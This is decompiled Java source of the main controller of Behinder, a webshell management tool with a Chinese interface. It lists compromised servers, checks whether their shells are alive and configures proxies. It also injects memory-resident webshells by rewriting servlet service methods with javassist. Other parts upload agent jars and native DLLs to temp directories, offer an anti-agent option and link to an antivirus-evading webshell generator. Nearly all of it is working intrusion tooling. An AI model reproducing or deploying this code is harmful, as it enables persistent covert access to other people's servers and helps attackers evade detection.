/*
 * Decompiled with CFR 0.153-SNAPSHOT (d6f6758-dirty).
 */
package net.rebeyond.behinder.ui.controller;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.net.Authenticator;
import java.net.InetSocketAddress;
import java.net.PasswordAuthentication;
import java.net.Proxy;
import java.net.URL;
import java.security.SecureRandom;
import java.sql.Timestamp;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Base64;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import java.util.Random;
import java.util.jar.JarEntry;
import java.util.regex.Pattern;
import java.util.stream.Collectors;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;
import java.util.zip.ZipOutputStream;
import javafx.application.Platform;
import javafx.beans.property.SimpleStringProperty;
import javafx.beans.property.StringProperty;
import javafx.beans.value.ObservableValue;
import javafx.collections.FXCollections;
import javafx.collections.ObservableList;
import javafx.fxml.FXML;
import javafx.fxml.FXMLLoader;
import javafx.geometry.Insets;
import javafx.geometry.Pos;
import javafx.scene.Node;
import javafx.scene.Parent;
import javafx.scene.Scene;
import javafx.scene.control.Alert;
import javafx.scene.control.Button;
import javafx.scene.control.ButtonType;
import javafx.scene.control.CheckBox;
import javafx.scene.control.ComboBox;
import javafx.scene.control.ContextMenu;
import javafx.scene.control.Label;
import javafx.scene.control.MenuItem;
import javafx.scene.control.RadioButton;
import javafx.scene.control.SelectionMode;
import javafx.scene.control.SeparatorMenuItem;
import javafx.scene.control.TableCell;
import javafx.scene.control.TableColumn;
import javafx.scene.control.TableRow;
import javafx.scene.control.TableView;
import javafx.scene.control.TextArea;
import javafx.scene.control.TextField;
import javafx.scene.control.ToggleGroup;
import javafx.scene.control.TreeItem;
import javafx.scene.control.TreeView;
import javafx.scene.image.Image;
import javafx.scene.image.ImageView;
import javafx.scene.input.Clipboard;
import javafx.scene.input.ClipboardContent;
import javafx.scene.layout.GridPane;
import javafx.scene.layout.HBox;
import javafx.scene.paint.Color;
import javafx.stage.FileChooser;
import javafx.stage.Stage;
import javafx.stage.Window;
import javassist.ByteArrayClassPath;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtMethod;
import javassist.NotFoundException;
import net.rebeyond.behinder.core.Constants;
import net.rebeyond.behinder.core.ICrypt;
import net.rebeyond.behinder.core.Params;
import net.rebeyond.behinder.core.ShellService;
import net.rebeyond.behinder.dao.ShellManager;
import net.rebeyond.behinder.dao.TransProtocolDao;
import net.rebeyond.behinder.entity.TransProtocol;
import net.rebeyond.behinder.ui.controller.MainWindowController;
import net.rebeyond.behinder.ui.controller.TransProtocolPaneController;
import net.rebeyond.behinder.utils.OKHttpClientUtil;
import net.rebeyond.behinder.utils.Utils;
import org.json.JSONArray;
import org.json.JSONObject;

public class MainController {
    @FXML
    private TreeView treeview;
    @FXML
    private TableView shellListTable;
    @FXML
    private TableColumn idCol;
    @FXML
    private TableColumn urlCol;
    @FXML
    private TableColumn ipCol;
    @FXML
    private TableColumn typeCol;
    @FXML
    private TableColumn osCol;
    @FXML
    private TableColumn commentCol;
    @FXML
    private TableColumn addTimeCol;
    @FXML
    private TableColumn statusCol;
    @FXML
    private MenuItem proxySetupBtn;
    @FXML
    private Label checkAliveBtn;
    @FXML
    private Label importBtn;
    @FXML
    private Label transProtocolBtn;
    @FXML
    private Label freeShellBtn;
    @FXML
    private TextField searchShellTxt;
    @FXML
    private Label statusLabel;
    @FXML
    private Label versionLabel;
    @FXML
    private Label authorLabel;
    @FXML
    private Label searchShellLabel;
    @FXML
    private Label proxyStatusLabel;
    @FXML
    private TreeView catagoryTreeView;
    private ComboBox transProtocolCombo = new ComboBox();
    private ShellManager shellManager;
    private TransProtocolDao transProtocolDao;
    private Map<String, Map<String, Object>> targetClasses = new HashMap<String, Map<String, Object>>();
    public static Map<String, Object> currentProxy = new HashMap<String, Object>();
    private int COL_INDEX_URL = 0;
    private int COL_INDEX_IP = 1;
    private int COL_INDEX_TYPE = 2;
    private int COL_INDEX_OS = 3;
    private int COL_INDEX_COMMENT = 4;
    private int COL_INDEX_ADDTIME = 5;
    private int COL_INDEX_STATUS = 6;
    private int COL_INDEX_ID = 7;
    private int COL_INDEX_MEMTYPE = 8;

    public MainController() {
        try {
            this.shellManager = new ShellManager();
            this.transProtocolDao = new TransProtocolDao();
        } catch (Exception e) {
            this.showErrorMessage("\u9519\u8bef", "\u6570\u636e\u5e93\u6587\u4ef6\u4e22\u5931");
            System.exit(0);
        }
    }

    public void initialize() {
        try {
            this.initCatagoryList();
            this.initShellList();
            this.initToolbar();
            this.initBottomBar();
            this.initMemshellTargetClassMap();
            this.loadProxy();
        } catch (Exception exception) {
            // empty catch block
        }
    }

    private void initBottomBar() {
        String TIP_FOR_VERSION = "\u4fdd\u7559\u7248\u6743\u662f\u5bf9\u539f\u521b\u57fa\u672c\u7684\u5c0a\u91cd\uff1a\uff09";
        this.versionLabel.setText(String.format(this.versionLabel.getText(), Constants.VERSION));
        this.authorLabel.setText(Constants.AUTHOR);
    }

    private void loadProxy() throws Exception {
        JSONObject proxyObj = this.shellManager.findProxy("default");
        int status = proxyObj.getInt("status");
        String type = proxyObj.getString("type");
        String ip = proxyObj.getString("ip");
        String port = proxyObj.get("port").toString();
        String username = proxyObj.getString("username");
        String password = proxyObj.getString("password");
        if (status == Constants.PROXY_ENABLE) {
            currentProxy.put("username", username);
            currentProxy.put("password", password);
            InetSocketAddress proxyAddr = new InetSocketAddress(ip, Integer.parseInt(port));
            Proxy proxy = null;
            if (type.equals("HTTP")) {
                proxy = new Proxy(Proxy.Type.HTTP, proxyAddr);
                currentProxy.put("proxy", proxy);
            } else if (type.equals("SOCKS")) {
                proxy = new Proxy(Proxy.Type.SOCKS, proxyAddr);
                currentProxy.put("proxy", proxy);
            }
            OKHttpClientUtil.setProxy(proxy);
            this.proxyStatusLabel.getGraphic().setVisible(true);
            this.proxyStatusLabel.setText("\u4ee3\u7406\u751f\u6548\u4e2d");
        }
    }

    private void initIcons() {
        try {
            this.searchShellLabel.setGraphic(new ImageView(new Image(new ByteArrayInputStream(Utils.getResourceData("net/rebeyond/behinder/resource/search.png")))));
        } catch (Exception exception) {
            // empty catch block
        }
    }

    private void initToolbar() {
        this.initIcons();
        this.proxySetupBtn.setOnAction(event -> {
            Alert inputDialog = new Alert(Alert.AlertType.NONE);
            inputDialog.setResizable(true);
            Window window = inputDialog.getDialogPane().getScene().getWindow();
            window.setOnCloseRequest(e -> window.hide());
            ToggleGroup statusGroup = new ToggleGroup();
            RadioButton enableRadio = new RadioButton("\u542f\u7528");
            RadioButton disableRadio = new RadioButton("\u7981\u7528");
            enableRadio.setToggleGroup(statusGroup);
            disableRadio.setToggleGroup(statusGroup);
            HBox statusHbox = new HBox();
            statusHbox.setSpacing(10.0);
            statusHbox.getChildren().add(enableRadio);
            statusHbox.getChildren().add(disableRadio);
            GridPane proxyGridPane = new GridPane();
            proxyGridPane.setVgap(15.0);
            proxyGridPane.setPadding(new Insets(20.0, 20.0, 0.0, 10.0));
            Label typeLabel = new Label("\u7c7b\u578b\uff1a");
            ComboBox<String> typeCombo = new ComboBox<String>();
            typeCombo.setItems(FXCollections.observableArrayList("HTTP", "SOCKS"));
            typeCombo.getSelectionModel().select(0);
            Label IPLabel = new Label("IP\u5730\u5740\uff1a");
            TextField IPText = new TextField();
            Label PortLabel = new Label("\u7aef\u53e3\uff1a");
            TextField PortText = new TextField();
            Label userNameLabel = new Label("\u7528\u6237\u540d\uff1a");
            TextField userNameText = new TextField();
            Label passwordLabel = new Label("\u5bc6\u7801\uff1a");
            TextField passwordText = new TextField();
            Button cancelBtn = new Button("\u53d6\u6d88");
            Button saveBtn = new Button("\u4fdd\u5b58");
            saveBtn.setDefaultButton(true);
            try {
                JSONObject proxyObj = this.shellManager.findProxy("default");
                if (proxyObj != null) {
                    int status = proxyObj.getInt("status");
                    if (status == Constants.PROXY_ENABLE) {
                        enableRadio.setSelected(true);
                    } else if (status == Constants.PROXY_DISABLE) {
                        disableRadio.setSelected(true);
                    }
                    String type = proxyObj.getString("type");
                    if (type.equals("HTTP")) {
                        typeCombo.getSelectionModel().select(0);
                    } else if (type.equals("SOCKS")) {
                        typeCombo.getSelectionModel().select(1);
                    }
                    String ip = proxyObj.getString("ip");
                    String port = proxyObj.get("port").toString();
                    IPText.setText(ip);
                    PortText.setText(port);
                    String username = proxyObj.getString("username");
                    String password = proxyObj.getString("password");
                    userNameText.setText(username);
                    passwordText.setText(password);
                }
            } catch (Exception e2) {
                this.statusLabel.setText("\u4ee3\u7406\u670d\u52a1\u5668\u914d\u7f6e\u52a0\u8f7d\u5931\u8d25\u3002");
            }
            saveBtn.setOnAction(e -> {
                if (disableRadio.isSelected()) {
                    currentProxy.put("proxy", null);
                    OKHttpClientUtil.setProxy(null);
                    this.proxyStatusLabel.getGraphic().setVisible(false);
                    this.proxyStatusLabel.setText("");
                    try {
                        this.shellManager.updateProxy("default", typeCombo.getSelectionModel().getSelectedItem().toString(), IPText.getText(), PortText.getText(), userNameText.getText(), passwordText.getText(), Constants.PROXY_DISABLE);
                    } catch (Exception exception) {
                        // empty catch block
                    }
                    inputDialog.getDialogPane().getScene().getWindow().hide();
                    return;
                }
                try {
                    this.shellManager.updateProxy("default", typeCombo.getSelectionModel().getSelectedItem().toString(), IPText.getText(), PortText.getText(), userNameText.getText(), passwordText.getText(), Constants.PROXY_ENABLE);
                } catch (Exception exception) {
                    // empty catch block
                }
                if (!userNameText.getText().trim().equals("")) {
                    final String proxyUser = userNameText.getText().trim();
                    final String proxyPassword = passwordText.getText();
                    Authenticator.setDefault(new Authenticator(){

                        @Override
                        public PasswordAuthentication getPasswordAuthentication() {
                            return new PasswordAuthentication(proxyUser, proxyPassword.toCharArray());
                        }
                    });
                } else {
                    Authenticator.setDefault(null);
                }
                currentProxy.put("username", userNameText.getText());
                currentProxy.put("password", passwordText.getText());
                InetSocketAddress proxyAddr = new InetSocketAddress(IPText.getText(), Integer.parseInt(PortText.getText()));
                String type = typeCombo.getValue().toString();
                Proxy proxy = null;
                if (type.equals("HTTP")) {
                    proxy = new Proxy(Proxy.Type.HTTP, proxyAddr);
                    currentProxy.put("proxy", proxy);
                } else if (type.equals("SOCKS")) {
                    proxy = new Proxy(Proxy.Type.SOCKS, proxyAddr);
                    currentProxy.put("proxy", proxy);
                }
                OKHttpClientUtil.setProxy(proxy);
                this.proxyStatusLabel.getGraphic().setVisible(true);
                this.proxyStatusLabel.setText("\u4ee3\u7406\u751f\u6548\u4e2d");
                inputDialog.getDialogPane().getScene().getWindow().hide();
            });
            cancelBtn.setOnAction(e -> inputDialog.getDialogPane().getScene().getWindow().hide());
            proxyGridPane.add(statusHbox, 1, 0);
            proxyGridPane.add(typeLabel, 0, 1);
            proxyGridPane.add(typeCombo, 1, 1);
            proxyGridPane.add(IPLabel, 0, 2);
            proxyGridPane.add(IPText, 1, 2);
            proxyGridPane.add(PortLabel, 0, 3);
            proxyGridPane.add(PortText, 1, 3);
            proxyGridPane.add(userNameLabel, 0, 4);
            proxyGridPane.add(userNameText, 1, 4);
            proxyGridPane.add(passwordLabel, 0, 5);
            proxyGridPane.add(passwordText, 1, 5);
            HBox buttonBox = new HBox();
            buttonBox.setSpacing(20.0);
            buttonBox.setAlignment(Pos.CENTER);
            buttonBox.getChildren().add(cancelBtn);
            buttonBox.getChildren().add(saveBtn);
            GridPane.setColumnSpan(buttonBox, 2);
            proxyGridPane.add(buttonBox, 0, 6);
            inputDialog.getDialogPane().setContent(proxyGridPane);
            inputDialog.showAndWait();
        });
        this.checkAliveBtn.setOnMouseClicked(event -> {
            Alert alert = new Alert(Alert.AlertType.CONFIRMATION);
            alert.setResizable(true);
            alert.setHeaderText("");
            alert.setContentText("\u8bf7\u786e\u8ba4\u662f\u5426\u6279\u91cf\u68c0\u6d4b\u7f51\u7ad9\u5217\u8868\u4e2d\u6240\u6709\u7ad9\u70b9\u7684\u5b58\u6d3b\u72b6\u6001\uff1f");
            Optional result = alert.showAndWait();
            if (result.get() == ButtonType.CANCEL) {
                return;
            }
            int[] current = new int[]{0};
            int total = this.shellListTable.getItems().size();
            for (Object item : this.shellListTable.getItems()) {
                Runnable runner = () -> {
                    int shellID = this.getShellID((ArrayList)item);
                    String shellUrl = this.getShellUrl((ArrayList)item);
                    try {
                        JSONObject shellEntity = this.shellManager.findShell(shellID);
                        ShellService shellService = new ShellService(shellEntity);
                        boolean isAlive = shellService.doConnect();
                        this.shellManager.setShellStatus(shellID, Constants.SHELL_STATUS_ALIVE);
                    } catch (Exception e) {
                        try {
                            this.shellManager.setShellStatus(shellID, Constants.SHELL_STATUS_DEAD);
                        } catch (Exception exception) {
                            // empty catch block
                        }
                    } finally {
                        Platform.runLater(() -> this.statusLabel.setText(String.format("\u6b63\u5728\u68c0\u6d4b:%s(%d/%d)", shellUrl, current[0], total)));
                        MainController mainController = this;
                        synchronized (mainController) {
                            current[0] = current[0] + 1;
                        }
                        if (current[0] == total) {
                            Platform.runLater(() -> this.statusLabel.setText("\u5168\u90e8\u68c0\u6d4b\u5b8c\u6210\u3002"));
                        }
                    }
                };
                Thread workThrad = new Thread(runner);
                workThrad.start();
            }
        });
        this.searchShellTxt.textProperty().addListener((observable2, oldValue, newValue) -> {
            try {
                this.shellListTable.getItems().clear();
                JSONArray shellList = this.shellManager.findShellByUrl((String)newValue);
                this.fillShellRows(shellList);
            } catch (Exception exception) {
                // empty catch block
            }
        });
        this.importBtn.setOnMouseClicked(event -> {
            try {
                this.importData();
            } catch (Exception e) {
                this.statusLabel.setText("\u5bfc\u5165\u5931\u8d25\uff1a" + e.getMessage());
            }
        });
        this.transProtocolBtn.setOnMouseClicked(event -> {
            FXMLLoader loader = new FXMLLoader(this.getClass().getResource("/net/rebeyond/behinder/ui/TransProtocolPane.fxml"));
            try {
                Parent transProtocolPane = (Parent)loader.load();
                TransProtocolPaneController transProtocolPaneController = (TransProtocolPaneController)loader.getController();
                transProtocolPaneController.init();
                Stage stage = new Stage();
                stage.setTitle("\u4f20\u8f93\u534f\u8bae\u914d\u7f6e");
                stage.getIcons().add(new Image(new ByteArrayInputStream(Utils.getResourceData("net/rebeyond/behinder/resource/logo.jpg"))));
                Scene scene = new Scene(transProtocolPane);
                scene.getRoot().setStyle("-fx-font-family: 'Arial'");
                stage.setScene(scene);
                stage.show();
            } catch (Exception e) {
                e.printStackTrace();
            }
        });
        this.freeShellBtn.setOnMouseClicked(event -> {
            FXMLLoader loader = new FXMLLoader(this.getClass().getResource("/net/rebeyond/behinder/ui/FreeShellPane.fxml"));
            try {
                Parent freeShellPane = (Parent)loader.load();
                Stage stage = new Stage();
                stage.setTitle("\u514d\u6740Webshell\u751f\u6210");
                stage.getIcons().add(new Image(new ByteArrayInputStream(Utils.getResourceData("net/rebeyond/behinder/resource/logo.jpg"))));
                Scene scene = new Scene(freeShellPane);
                scene.getRoot().setStyle("-fx-font-family: 'Arial'");
                stage.setScene(scene);
                stage.show();
            } catch (Exception e) {
                e.printStackTrace();
            }
        });
    }

    private boolean checkSingleAlive() {
        return true;
    }

    private void injectMemShell(int shellID, String type, String path, boolean isAntiAgent) {
        this.statusLabel.setText("\u6b63\u5728\u690d\u5165\u5185\u5b58\u9a6c\u2026\u2026");
        Runnable runner = () -> {
            try {
                if (!path.startsWith("/")) {
                    Platform.runLater(() -> {
                        Utils.showErrorMessage("\u9519\u8bef", "\u8def\u5f84\u5fc5\u987b\u4ee5\"/\"\u5f00\u5934");
                        this.statusLabel.setText("\u5185\u5b58\u9a6c\u690d\u5165\u9519\u8bef\uff0c\u8def\u5f84\u5fc5\u987b\u4ee5\"/\"\u5f00\u5934");
                    });
                    return;
                }
                Pattern.compile(path);
                JSONObject shellEntity = this.shellManager.findShell(shellID);
                ShellService shellService = new ShellService(shellEntity);
                shellService.doConnect();
                String osInfo = shellEntity.getString("os");
                if (osInfo == null || osInfo.equals("")) {
                    int randStringLength = new SecureRandom().nextInt(3000);
                    String randString = Utils.getRandomString(randStringLength);
                    JSONObject basicInfoObj = new JSONObject(shellService.getBasicInfo(randString));
                    osInfo = new String(Base64.getDecoder().decode(basicInfoObj.getString("osInfo")), "UTF-8").toLowerCase();
                }
                int osType = Utils.getOSType(osInfo);
                if (type.equals("AgentNoFile")) {
                    this.injectAgentNoFile(shellService, path, isAntiAgent);
                } else if (type.equals("Agent")) {
                    this.injectAgent(shellService, osType, path, isAntiAgent);
                }
                this.addMemShellRow(shellEntity, type, path);
            } catch (Exception e) {
                e.printStackTrace();
                Platform.runLater(() -> this.statusLabel.setText("\u6ce8\u5165\u5931\u8d25\uff1a" + e.getMessage()));
            }
        };
        Thread worker = new Thread(runner);
        worker.start();
    }

    private void initMemshellTargetClassMap() {
        HashMap<String, Object> targetClassJavaxMap = new HashMap<String, Object>();
        targetClassJavaxMap.put("methodName", "service");
        ArrayList<String> paramJavaxClsStrList = new ArrayList<String>();
        paramJavaxClsStrList.add("javax.servlet.ServletRequest");
        paramJavaxClsStrList.add("javax.servlet.ServletResponse");
        targetClassJavaxMap.put("paramList", paramJavaxClsStrList);
        this.targetClasses.put("javax.servlet.http.HttpServlet", targetClassJavaxMap);
        HashMap<String, Object> targetClassJakartaMap = new HashMap<String, Object>();
        targetClassJakartaMap.put("methodName", "service");
        ArrayList<String> paramJakartaClsStrList = new ArrayList<String>();
        paramJakartaClsStrList.add("jakarta.servlet.ServletRequest");
        paramJakartaClsStrList.add("jakarta.servlet.ServletResponse");
        targetClassJakartaMap.put("paramList", paramJakartaClsStrList);
        this.targetClasses.put("javax.servlet.http.HttpServlet", targetClassJavaxMap);
        this.targetClasses.put("jakarta.servlet.http.HttpServlet", targetClassJakartaMap);
        HashMap<String, Object> targetClassWeblogicMap = new HashMap<String, Object>();
        targetClassWeblogicMap.put("methodName", "execute");
        ArrayList<String> paramWeblogicClsStrList = new ArrayList<String>();
        paramWeblogicClsStrList.add("javax.servlet.ServletRequest");
        paramWeblogicClsStrList.add("javax.servlet.ServletResponse");
        targetClassWeblogicMap.put("paramList", paramWeblogicClsStrList);
        this.targetClasses.put("weblogic.servlet.internal.ServletStubImpl", targetClassWeblogicMap);
    }

    private void injectAgentNoFile(ShellService shellService, String path, boolean isAntiAgent) throws Exception {
        JSONObject responseObj = shellService.getMemShellTargetClass();
        if (responseObj.getString("status").equals("success")) {
            JSONObject msgObj = new JSONObject(responseObj.getString("msg"));
            String className = msgObj.getString("className").replaceFirst("/", "").replace("/", ".").replace(".class", "");
            String classBody = msgObj.getString("classBody");
            byte[] targetClassByte = Base64.getDecoder().decode(classBody);
            ClassPool cp = ClassPool.getDefault();
            cp.insertClassPath(new ByteArrayClassPath(className, targetClassByte));
            CtClass targetClass = cp.get(className);
            Map<String, Object> targetClassMap = this.targetClasses.get(className);
            String methodName = targetClassMap.get("methodName").toString();
            List paramList = (List)targetClassMap.get("paramList");
            List<CtClass> paramClasses = new ArrayList<CtClass>();
            for (Object c : paramList) {
                CtClass ctClass = null;
                try {
                    ctClass = cp.get((String)c);
                } catch (NotFoundException e) {
                    e.printStackTrace();
                }
                paramClasses.add(ctClass);
            }
            CtMethod ctMethod = targetClass.getDeclaredMethod(methodName, paramClasses.toArray(new CtClass[paramClasses.size()]));
            ICrypt cryptor = shellService.getCryptor();
            ctMethod.insertBefore(String.format(className.startsWith("jakarta.") ? Constants.shellCodeWithDecrypt.replace("javax.servlet.", "jakarta.servlet.") : Constants.shellCodeWithDecrypt, path, Base64.getEncoder().encodeToString(cryptor.getDecodeClsBytes()), "Decrypt"));
            targetClass.detach();
            byte[] hackedClass = targetClass.toBytecode();
            JSONObject jSONObject = shellService.injectAgentNoFileMemShell(className, Base64.getEncoder().encodeToString(hackedClass), isAntiAgent);
        }
    }

    private byte[] personalizedAgentJar(String jarPath, String path, String decryptClassStr, String decryptName) throws Exception {
        HashMap<String, String> params = new HashMap<String, String>();
        params.put("path", path);
        params.put("decryptClassStr", decryptClassStr);
        params.put("decryptName", decryptName);
        params.put("shellCode", Constants.shellCodeWithDecrypt);
        String inJarFilePath = "net/rebeyond/behinder/payload/java/MemShell.class";
        String oldMemShellClsName = "net/rebeyond/behinder/payload/java/MemShell";
        String newMemShellClsName = Utils.getRandomClassName(oldMemShellClsName);
        byte[] entryBytes = Params.getParamedClass(Utils.getResourceData("net/rebeyond/behinder/resource/tools/MemShell.class"), params, newMemShellClsName);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        ZipOutputStream zipOutputStream = new ZipOutputStream(bos);
        ZipInputStream zipInputStream = new ZipInputStream(new ByteArrayInputStream(Utils.getResourceData(jarPath)));
        ZipEntry entry = zipInputStream.getNextEntry();
        while (entry != null) {
            if (entry.getName().equals(inJarFilePath)) {
                zipOutputStream.putNextEntry(new ZipEntry(newMemShellClsName + ".class"));
                zipOutputStream.write(entryBytes);
                zipOutputStream.closeEntry();
            } else if (entry.getName().equals("META-INF/MANIFEST.MF")) {
                zipOutputStream.putNextEntry(new JarEntry(entry.getName()));
                ByteArrayOutputStream contentBos = new ByteArrayOutputStream();
                byte[] content = new byte[(int)entry.getSize()];
                int length = zipInputStream.read(content);
                while (length > 0) {
                    contentBos.write(content, 0, length);
                    length = zipInputStream.read(content);
                }
                byte[] contentBytes = contentBos.toByteArray();
                contentBytes = Utils.replaceBytes(contentBytes, oldMemShellClsName.replace("/", ".").getBytes(), newMemShellClsName.replace("/", ".").getBytes());
                zipOutputStream.write(contentBytes);
                zipOutputStream.closeEntry();
            } else {
                zipOutputStream.putNextEntry(new JarEntry(entry.getName()));
                byte[] content = new byte[(int)entry.getSize()];
                int length = zipInputStream.read(content);
                while (length > 0) {
                    zipOutputStream.write(content, 0, length);
                    length = zipInputStream.read(content);
                }
                zipOutputStream.closeEntry();
            }
            entry = zipInputStream.getNextEntry();
        }
        zipOutputStream.close();
        return bos.toByteArray();
    }

    private void injectAgent(ShellService shellService, int osType, String path, boolean isAntiAgent) throws Exception {
        String libPath = Utils.getRandomString(6);
        libPath = osType == Constants.OS_TYPE_WINDOWS ? "c:/windows/temp/" + libPath : "/tmp/" + libPath;
        String jarPath = "net/rebeyond/behinder/resource/tools/tools_" + osType + ".jar";
        ICrypt cryptor = shellService.getCryptor();
        byte[] personalizedJarBytes = this.personalizedAgentJar(jarPath, path, Base64.getEncoder().encodeToString(cryptor.getDecodeClsBytes()), "Decrypt");
        JSONObject resObj = shellService.uploadFile(libPath, personalizedJarBytes, true);
        shellService.loadJar(libPath);
        JSONObject injectResult = shellService.injectAgentMemShell(libPath, path, Utils.getKey("rebeyond"), isAntiAgent);
        if (osType == Constants.OS_TYPE_WINDOWS) {
            try {
                JSONObject basicInfoMap = new JSONObject(shellService.getBasicInfo(Utils.getWhatever()).getString("msg"));
                String arch = new String(Base64.getDecoder().decode(basicInfoMap.getString("arch")), "UTF-8").toLowerCase();
                String remoteUploadPath = "c:/windows/temp/" + Utils.getRandomString(new Random().nextInt(10)) + ".log";
                if (arch.indexOf("64") >= 0) {
                    byte[] nativeLibraryFileContent = Utils.getResourceData("net/rebeyond/behinder/resource/native/JavaNative_x64.dll");
                    shellService.uploadFile(remoteUploadPath, nativeLibraryFileContent, true);
                    shellService.freeFile(remoteUploadPath, libPath);
                    if (isAntiAgent) {
                        JSONObject jSONObject = shellService.antiAgent(remoteUploadPath);
                    }
                    shellService.deleteFile(remoteUploadPath);
                } else {
                    byte[] nativeLibraryFileContent = Utils.getResourceData("net/rebeyond/behinder/resource/native/JavaNative_x32.dll");
                    shellService.uploadFile(remoteUploadPath, nativeLibraryFileContent, true);
                    JSONObject resultObj = shellService.freeFile(remoteUploadPath, libPath);
                    if (isAntiAgent) {
                        shellService.antiAgent(remoteUploadPath);
                    }
                    shellService.deleteFile(remoteUploadPath);
                }
            } catch (Exception e) {
                e.printStackTrace();
            }
        }
    }

    private void addMemShellRow(JSONObject shellEntity, String type, String path) {
        try {
            String memUrl = Utils.getBaseUrl(shellEntity.getString("url")) + path;
            shellEntity.put("url", memUrl);
            int memType = this.getMemTypeFromType(type);
            shellEntity.put("memType", memType);
            this.addShell(shellEntity);
            this.loadShellList();
            this.shellListTable.getSelectionModel().select(this.shellListTable.getItems().size() - 1);
            Platform.runLater(() -> this.statusLabel.setText("\u6ce8\u5165\u5b8c\u6210\u3002"));
        } catch (Exception e) {
            Platform.runLater(() -> this.statusLabel.setText("\u6ce8\u5165\u5b8c\u6210\uff0c\u4f46\u662fshell\u5165\u5e93\u5931\u8d25\uff1a" + e.getMessage()));
        }
    }

    private void clearRemoteDll() {
    }

    private void initCatagoryList() throws Exception {
        this.initCatagoryTree();
        this.initCatagoryMenu();
    }

    private void initShellList() throws Exception {
        this.initShellTable();
        this.loadShellList();
        this.loadContextMenu();
    }

    private void initShellTable() throws Exception {
        this.shellListTable.getSelectionModel().setSelectionMode(SelectionMode.MULTIPLE);
        ObservableList tcs = this.shellListTable.getColumns();
        for (int i = 1; i < tcs.size(); ++i) {
            int j = i - 1;
            ((TableColumn)tcs.get(i)).setCellValueFactory(data -> (ObservableValue)((List)((TableColumn.CellDataFeatures)data).getValue()).get(j));
        }
        this.idCol.setCellFactory(col -> {
            TableCell<Alert, String> cell = new TableCell<Alert, String>(){

                @Override
                public void updateItem(String item, boolean empty) {
                    super.updateItem(item, empty);
                    this.setText(null);
                    this.setGraphic(null);
                    if (!empty) {
                        int rowIndex = this.getIndex() + 1;
                        this.setText(String.valueOf(rowIndex));
                        this.setAlignment(Pos.CENTER);
                    }
                }
            };
            return cell;
        });
        this.statusCol.setCellFactory(col -> {
            TableCell<Alert, String> cell = new TableCell<Alert, String>(){

                @Override
                public void updateItem(String item, boolean empty) {
                    super.updateItem(item, empty);
                    if (empty) {
                        this.setGraphic(null);
                        return;
                    }
                    Object rowItem = this.getTableRow().getItem();
                    if (rowItem == null) {
                        this.setGraphic(null);
                        return;
                    }
                    try {
                        String memType = ((StringProperty)((List)this.getTableRow().getItem()).get(MainController.this.COL_INDEX_MEMTYPE)).getValue();
                        String iconPath = null;
                        if (item.equals("0")) {
                            iconPath = memType.equals("0") ? "net/rebeyond/behinder/resource/alive.png" : "net/rebeyond/behinder/resource/memshell_alive.png";
                        } else if (item.equals("1")) {
                            iconPath = memType.equals("0") ? "net/rebeyond/behinder/resource/dead.png" : "net/rebeyond/behinder/resource/memshell_dead.png";
                        }
                        Image image = new Image(new ByteArrayInputStream(Utils.getResourceData(iconPath)));
                        this.setGraphic(new ImageView(image));
                        this.setAlignment(Pos.CENTER);
                    } catch (Exception e) {
                        e.printStackTrace();
                        this.setText(item);
                    }
                }
            };
            return cell;
        });
        this.shellListTable.setRowFactory(tv -> {
            TableRow row = new TableRow();
            row.setOnMouseClicked(event -> {
                if (event.getClickCount() == 2 && !row.isEmpty()) {
                    String url = ((StringProperty)((List)row.getItem()).get(this.COL_INDEX_URL)).getValue();
                    String shellID = ((StringProperty)((List)row.getItem()).get(this.COL_INDEX_ID)).getValue();
                    try {
                        this.openShell(url, shellID, false);
                    } catch (Exception e) {
                        e.printStackTrace();
                        this.statusLabel.setText("shell\u6253\u5f00\u5931\u8d25\u3002");
                    }
                }
            });
            return row;
        });
    }

    private boolean checkUrl(String urlString) {
        try {
            URL url = new URL(urlString.trim());
            return true;
        } catch (Exception e) {
            this.showErrorMessage("\u9519\u8bef", "URL\u683c\u5f0f\u9519\u8bef");
            return false;
        }
    }

    private boolean checkPassword(String password) {
        if (password.length() > 255) {
            this.showErrorMessage("\u9519\u8bef", "\u5bc6\u7801\u957f\u5ea6\u4e0d\u5e94\u5927\u4e8e255\u4e2a\u5b57\u7b26");
            return false;
        }
        if (password.length() < 1) {
            this.showErrorMessage("\u9519\u8bef", "\u5bc6\u7801\u4e0d\u80fd\u4e3a\u7a7a\uff0c\u8bf7\u8f93\u5165\u5bc6\u7801");
            return false;
        }
        return true;
    }

    private boolean checkTransProtocolId(ComboBox transProtocolCombo) {
        if (transProtocolCombo.getUserData() == null || transProtocolCombo.getValue() == null) {
            this.showErrorMessage("\u9519\u8bef", "\u4f20\u8f93\u534f\u8bae\u4e0d\u80fd\u4e3a\u7a7a");
            return false;
        }
        return true;
    }

    private void showShellDialog(int shellID) throws Exception {
        Alert alert = new Alert(Alert.AlertType.NONE);
        alert.setResizable(true);
        Window window = alert.getDialogPane().getScene().getWindow();
        window.setOnCloseRequest(e -> window.hide());
        alert.setTitle("\u65b0\u589eShell");
        Stage stage = (Stage)alert.getDialogPane().getScene().getWindow();
        stage.getIcons().add(new Image(new ByteArrayInputStream(Utils.getResourceData("net/rebeyond/behinder/resource/logo.jpg"))));
        alert.setHeaderText("");
        TextField urlText = new TextField();
        TextField passText = new TextField();
        ComboBox<String> shellTypeCombo = new ComboBox<String>();
        ObservableList<String> typeList = FXCollections.observableArrayList("jsp", "php", "aspx", "asp");
        shellTypeCombo.setItems(typeList);
        ToggleGroup transTypeGroup = new ToggleGroup();
        RadioButton legacyRadio = new RadioButton("\u9ed8\u8ba4");
        legacyRadio.setUserData("legacy");
        RadioButton customizedRadio = new RadioButton("\u81ea\u5b9a\u4e49");
        customizedRadio.setUserData("customized");
        legacyRadio.setToggleGroup(transTypeGroup);
        customizedRadio.setToggleGroup(transTypeGroup);
        Label typeTipLabel = new Label();
        typeTipLabel.setText("* \u9ed8\u8ba4\uff1a\u4f7f\u7528\u51b0\u874ev3.0\u5185\u7f6e\u52a0\u5bc6\u6a21\u5f0f");
        typeTipLabel.setTextFill(Color.RED);
        HBox transTypeHbox = new HBox();
        transTypeHbox.setSpacing(10.0);
        transTypeHbox.getChildren().add(legacyRadio);
        transTypeHbox.getChildren().add(customizedRadio);
        transTypeHbox.getChildren().add(typeTipLabel);
